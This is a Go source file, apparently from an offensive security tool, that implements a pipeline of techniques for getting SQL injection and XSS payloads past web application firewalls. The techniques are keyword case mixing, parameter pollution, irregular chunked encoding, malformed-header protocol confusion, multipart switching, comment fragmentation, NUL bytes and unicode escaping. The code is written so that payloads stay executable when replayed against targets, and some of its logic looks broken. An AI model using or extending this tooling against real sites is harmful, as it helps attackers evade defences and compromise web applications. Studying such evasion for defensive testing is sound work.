// evasions.go 实现多种 WAF 绕过技术,每个技术实现 Evasion 接口,
// 可被 Pipeline 串联调用以构造复合规避流水线。
//
// 所有 Evasion 实现均为无状态、可并发安全调用;Apply 不修改输入切片。
// Apply 返回的变换结果应当可被后续 HTTP 客户端发送(用于 TestEvasion 重放),
// 因此变换操作符应保持 payload 语义可执行——即变换后的 payload 仍可被目标
// 应用解析为原始语义(如 SQL 注释插入后 SQL 仍可执行)。
package waf_bypass

import (
	"fmt"
	"net/http"
	"net/url"
	"strings"

	"shadowless/backend/utils"
)

// Evasion 是所有 WAF 绕过技术的统一接口。
// Apply 接收原始 input 字节与可选 params,返回变换后的字节切片。
// 实现必须不修改 input 切片;返回的切片可独立使用。
type Evasion interface {
	// Apply 对 input 应用绕过变换,返回变换后的字节切片。
	Apply(input []byte, params map[string]interface{}) ([]byte, error)
	// Name 返回该绕过技术的唯一标识,用于 Pipeline 注册与 DSL 引用。
	Name() string
}

// RandomCaseEvasion 对输入字节按约 50% 概率翻转每个字母的大小写,
// 用于绕过基于关键字大小写的 WAF 规则(如 SELECT -> SeLeCt)。
type RandomCaseEvasion struct{}

// Apply 实现 Evasion 接口,委托给 utils.RandomCase。
func (e RandomCaseEvasion) Apply(input []byte, params map[string]interface{}) ([]byte, error) {
	if len(input) == 0 {
		return nil, nil
	}
	return []byte(utils.RandomCase(string(input))), nil
}

// Name 返回 "random_case"。
func (e RandomCaseEvasion) Name() string { return "random_case" }

// KeywordReplaceEvasion 按预定义映射表将 SQL 关键字替换为等价的混排形式,
// 如 SELECT -> SeLeCt、UNION -> UnIoN,以打散基于大小写敏感的连续匹配规则。
//
// 可通过 params["replacements"] 传入自定义映射 map[string]string;
// 未提供时使用内置默认映射。
type KeywordReplaceEvasion struct{}

// defaultKeywordReplacements 是默认的关键字替换映射,覆盖常见 SQL/XSS 关键字。
var defaultKeywordReplacements = map[string]string{
	"SELECT":  "SeLeCt",
	"UNION":   "UnIoN",
	"INSERT":  "InSeRt",
	"UPDATE":  "UpDaTe",
	"DELETE":  "DeLeTe",
	"DROP":    "DrOp",
	"FROM":    "FrOm",
	"WHERE":   "WhErE",
	"AND":     "AnD",
	"OR":      "Or",
	"SCRIPT":  "ScRiPt",
	"ALERT":   "AlErT",
	"ONERROR": "OnErRoR",
}

// Apply 实现 Evasion 接口。
// params["replacements"] 可为 map[string]string,提供自定义替换映射;
// params["comment_insert"] 为 true 时在每个关键字内插入 /**/ 注释进一步打散。
func (e KeywordReplaceEvasion) Apply(input []byte, params map[string]interface{}) ([]byte, error) {
	if len(input) == 0 {
		return nil, nil
	}
	replacements := defaultKeywordReplacements
	if r, ok := params["replacements"].(map[string]string); ok && len(r) > 0 {
		replacements = r
	}
	s := string(input)
	for old, new := range replacements {
		s = strings.ReplaceAll(s, old, new)
		s = strings.ReplaceAll(s, strings.ToLower(old), strings.ToLower(new))
	}
	if b, ok := params["comment_insert"].(bool); ok && b {
		s = utils.InsertComment(s, "/**/")
	}
	return []byte(s), nil
}

// Name 返回 "keyword_replace"。
func (e KeywordReplaceEvasion) Name() string { return "keyword_replace" }

// HPPEvasion 通过 HTTP 参数污染(HPP)实现绕过: 在原始 payload 中同名参数
// 多次传递,利用不同 WAF/后端对同名参数取值策略的差异(取首/取尾/拼接)绕过。
//
// 例如原始 "id=1 UNION SELECT" 经 HPP 后可变为 "id=1&id=UNION SELECT"。
type HPPEvasion struct{}

// Apply 实现 Evasion 接口。
// params["param"] 指定要拆分的参数名(默认 "id")。
// params["count"] 指定拆分份数(默认 2)。
// 输入应形如 "id=1 UNION SELECT" 的查询参数串;输出为 "id=...&id=..." 形式。
func (e HPPEvasion) Apply(input []byte, params map[string]interface{}) ([]byte, error) {
	if len(input) == 0 {
		return nil, nil
	}
	param := "id"
	if p, ok := params["param"].(string); ok && p != "" {
		param = p
	}
	count := 2
	if c, ok := toInt(params["count"]); ok && c > 1 {
		count = c
	}
	s := string(input)
	// 切分原始 payload 的 "key=value" 形式。
	eqIdx := strings.Index(s, "=")
	var value string
	if eqIdx >= 0 {
		if param == "" {
			param = s[:eqIdx]
		}
		value = s[eqIdx+1:]
	} else {
		value = s
	}
	// 将 value 切成 count 段,每段独立作为同名参数的值。
	parts := splitEvenly(value, count)
	out := make([]string, 0, count)
	for _, p := range parts {
		out = append(out, url.QueryEscape(param)+"="+url.QueryEscape(p))
	}
	return []byte(strings.Join(out, "&")), nil
}

// Name 返回 "hpp"。
func (e HPPEvasion) Name() string { return "hpp" }

// ChunkedTransferEvasion 通过将 payload 切分为多个不规则大小的分块并以
// Transfer-Encoding: chunked 编码输出,绕过基于 Content-Length 与正文的 WAF 规则。
//
// 输出格式为 RFC 7230 chunked 编码字符串,以 "0\r\n\r\n" 结尾。
type ChunkedTransferEvasion struct{}

// Apply 实现 Evasion 接口。
// params["chunks"] 指定切分份数(默认 4)。
// params["irregular"] 为 true 时使用不规则分块大小(默认 true)。
func (e ChunkedTransferEvasion) Apply(input []byte, params map[string]interface{}) ([]byte, error) {
	if len(input) == 0 {
		return nil, nil
	}
	chunks := 4
	if c, ok := toInt(params["chunks"]); ok && c > 0 {
		chunks = c
	}
	irregular := true
	if b, ok := params["irregular"].(bool); ok {
		irregular = b
	}
	parts := splitEvenly(string(input), chunks)
	if irregular {
		// 通过随机重排分块大小,使每个 chunk 长度不一致,增加 WAF 解析难度。
		parts = irregularChunks(string(input), chunks)
	}
	var b strings.Builder
	for _, p := range parts {
		fmt.Fprintf(&b, "%x\r\n%s\r\n", len(p), p)
	}
	b.WriteString("0\r\n\r\n")
	return []byte(b.String()), nil
}

// Name 返回 "chunked_transfer"。
func (e ChunkedTransferEvasion) Name() string { return "chunked_transfer" }

// ProtocolConfusionEvasion 通过协议混淆绕过 WAF 解析,委托给 ProtocolConfusion
// 实现具体的 HTTP/0.9、流水线、畸形 Header、Transfer-Encoding 操控等手法。
//
// Apply 的输出为字节切片形式的混淆请求文本,调用方可直接通过原始 socket 发送。
// 该 Evasion 仅对 []byte 输入有意义,通常接收一个完整 HTTP 请求文本作为输入。
type ProtocolConfusionEvasion struct {
	// confusion 内部 ProtocolConfusion 实例,用于构造各类混淆请求。
	confusion *ProtocolConfusion
}

// NewProtocolConfusionEvasion 创建一个新的 ProtocolConfusionEvasion。
func NewProtocolConfusionEvasion() *ProtocolConfusionEvasion {
	return &ProtocolConfusionEvasion{confusion: NewProtocolConfusion()}
}

// Apply 实现 Evasion 接口。
// params["mode"] 指定混淆模式,取值:
//   - "http09": HTTP/0.9 风格(仅 GET + URL,无 Header)
//   - "pipeline": 流水线(将输入视为多个请求打包)
//   - "malformed_header": 畸形 Header(Content-Length: -1, 双 Content-Type)
//   - "transfer_encoding": Transfer-Encoding 操控(chunked/identity 混用)
//
// 默认使用 "malformed_header"。
func (e ProtocolConfusionEvasion) Apply(input []byte, params map[string]interface{}) ([]byte, error) {
	if len(input) == 0 {
		return nil, nil
	}
	mode := "malformed_header"
	if m, ok := params["mode"].(string); ok && m != "" {
		mode = m
	}
	req, err := http.NewRequest(http.MethodGet, "http://example.com/", strings.NewReader(string(input)))
	if err != nil {
		return nil, fmt.Errorf("protocol_confusion: build request: %w", err)
	}
	// 将输入视为请求体,以便后续混淆构造保留 payload。
	req.Body = nil
	req.ContentLength = int64(len(input))
	switch mode {
	case "http09":
		return e.confusion.HTTP09(req), nil
	case "pipeline":
		return e.confusion.Pipeline([]*http.Request{req}), nil
	case "transfer_encoding":
		return e.confusion.TransferEncodingManipulation(req), nil
	case "malformed_header":
		fallthrough
	default:
		return e.confusion.MalformedHeader(req), nil
	}
}

// Name 返回 "protocol_confusion"。
func (e ProtocolConfusionEvasion) Name() string { return "protocol_confusion" }

// ContentTypeSwitchEvasion 通过切换 Content-Type 实现 WAF 绕过: 将 payload
// 嵌入 multipart/form-data 边界结构中,绕过仅检查 application/x-www-form-urlencoded
// 请求体的 WAF 规则。
type ContentTypeSwitchEvasion struct{}

// Apply 实现 Evasion 接口。
// params["field"] 指定 multipart 字段名(默认 "data")。
// 输出为完整的 multipart/form-data 请求体字符串(含边界)。
func (e ContentTypeSwitchEvasion) Apply(input []byte, params map[string]interface{}) ([]byte, error) {
	if len(input) == 0 {
		return nil, nil
	}
	field := "data"
	if f, ok := params["field"].(string); ok && f != "" {
		field = f
	}
	boundary := "----shadowless" + utils.RandomString(8)
	var b strings.Builder
	fmt.Fprintf(&b, "--%s\r\n", boundary)
	fmt.Fprintf(&b, "Content-Disposition: form-data; name=\"%s\"\r\n\r\n", field)
	b.Write(input)
	b.WriteString("\r\n")
	fmt.Fprintf(&b, "--%s--\r\n", boundary)
	return []byte(b.String()), nil
}

// Name 返回 "content_type_switch"。
func (e ContentTypeSwitchEvasion) Name() string { return "content_type_switch" }

// FragmentInjectionEvasion 将 payload 切分为多个分片,通过注释或参数分隔符
// 分布在不同报文段中,使 WAF 难以在单次请求中重建完整 payload。
//
// 对于 SQL payload,使用 /**/ 注释连接各分片(语法仍可执行);
// 对于其他 payload,使用换行符连接。
type FragmentInjectionEvasion struct{}

// Apply 实现 Evasion 接口。
// params["chunks"] 指定分片数(默认 3)。
func (e FragmentInjectionEvasion) Apply(input []byte, params map[string]interface{}) ([]byte, error) {
	if len(input) == 0 {
		return nil, nil
	}
	chunks := 3
	if c, ok := toInt(params["chunks"]); ok && c > 0 {
		chunks = c
	}
	parts := splitEvenly(string(input), chunks)
	// 默认使用 SQL 注释连接,兼容 SELECT/**/... 形式。
	return []byte(strings.Join(parts, "/**/")), nil
}

// Name 返回 "fragment_injection"。
func (e FragmentInjectionEvasion) Name() string { return "fragment_injection" }

// NullByteEvasion 在 payload 关键位置插入 NUL 字节(\x00),
// 利用部分 WAF 在 NUL 处截断字符串的行为绕过关键字检测。
type NullByteEvasion struct{}

// Apply 实现 Evasion 接口。
// params["positions"] 可为 []int,指定插入位置(字节偏移);默认在 payload 中间插入。
func (e NullByteEvasion) Apply(input []byte, params map[string]interface{}) ([]byte, error) {
	if len(input) == 0 {
		return nil, nil
	}
	positions := []int{len(input) / 2}
	if p, ok := params["positions"].([]int); ok && len(p) > 0 {
		positions = p
	}
	return []byte(utils.InsertNullBytes(string(input), positions)), nil
}

// Name 返回 "null_byte"。
func (e NullByteEvasion) Name() string { return "null_byte" }

// CommentInsertionEvasion 在 payload 中按 SQL/HTML 风格插入注释,
// 打散关键字连续匹配。例如 "UNION SELECT" -> "UN/**/ION SEL/**/ECT"。
type CommentInsertionEvasion struct{}

// Apply 实现 Evasion 接口。
// params["comment"] 指定注释字符串(默认 "/**/")。
func (e CommentInsertionEvasion) Apply(input []byte, params map[string]interface{}) ([]byte, error) {
	if len(input) == 0 {
		return nil, nil
	}
	comment := "/**/"
	if c, ok := params["comment"].(string); ok && c != "" {
		comment = c
	}
	return []byte(utils.InsertComment(string(input), comment)), nil
}

// Name 返回 "comment_insertion"。
func (e CommentInsertionEvasion) Name() string { return "comment_insertion" }

// UnicodeEvasion 将 payload 中的非 ASCII 可打印字符编码为 \uXXXX 形式,
// 用于 JSON/JS 上下文中绕过基于关键字字符串匹配的 WAF 规则。
type UnicodeEvasion struct{}

// Apply 实现 Evasion 接口,委托给 utils.ToUnicodeEscape。
func (e UnicodeEvasion) Apply(input []byte, params map[string]interface{}) ([]byte, error) {
	if len(input) == 0 {
		return nil, nil
	}
	return []byte(utils.ToUnicodeEscape(string(input))), nil
}

// Name 返回 "unicode"。
func (e UnicodeEvasion) Name() string { return "unicode" }

// toInt 尝试将 interface{} 转换为 int,支持 int / int64 / float64。
// 转换失败时返回 (0, false)。
func toInt(v interface{}) (int, bool) {
	switch x := v.(type) {
	case int:
		return x, true
	case int64:
		return int(x), true
	case float64:
		return int(x), true
	}
	return 0, false
}

// splitEvenly 将字符串切分为 chunks 份近似等长子串,按 rune 处理避免破坏多字节字符。
func splitEvenly(s string, chunks int) []string {
	if chunks <= 0 {
		return []string{s}
	}
	if chunks == 1 {
		return []string{s}
	}
	return utils.SplitPayload(s, chunks)
}

// irregularChunks 将字符串切分为 chunks 份,使用伪随机大小使每份长度不一致。
// 主要用于 chunked 编码绕过场景,使每个 chunk 长度不可预测。
func irregularChunks(s string, chunks int) []string {
	if chunks <= 0 {
		return []string{s}
	}
	runes := []rune(s)
	n := len(runes)
	if n == 0 {
		return []string{""}
	}
	if chunks > n {
		chunks = n
	}
	// 为每个 chunk 分配一个随机权重,然后按权重比例分配字符。
	weights := make([]int, chunks)
	total := 0
	for i := range weights {
		// 权重在 1..3 之间,保证非零且不规则。
		w := utils.RandomInt(1, 3)
		weights[i] = w
		total += w
	}
	out := make([]string, 0, chunks)
	idx := 0
	for i := 0; i < chunks; i++ {
		size := n * weights[i] / total
		if i == chunks-1 {
			size = n - idx
		}
		if size < 0 {
			size = 0
		}
		end := idx + size
		if end > n {
			end = n
		}
		out = append(out, string(runes[idx:end]))
		idx = end
	}
	if idx < n {
		// 兜底: 将剩余字符追加到最后一项。
		if len(out) > 0 {
			out[len(out)-1] += string(runes[idx:])
		} else {
			out = append(out, string(runes[idx:]))
		}
	}
	return out
}


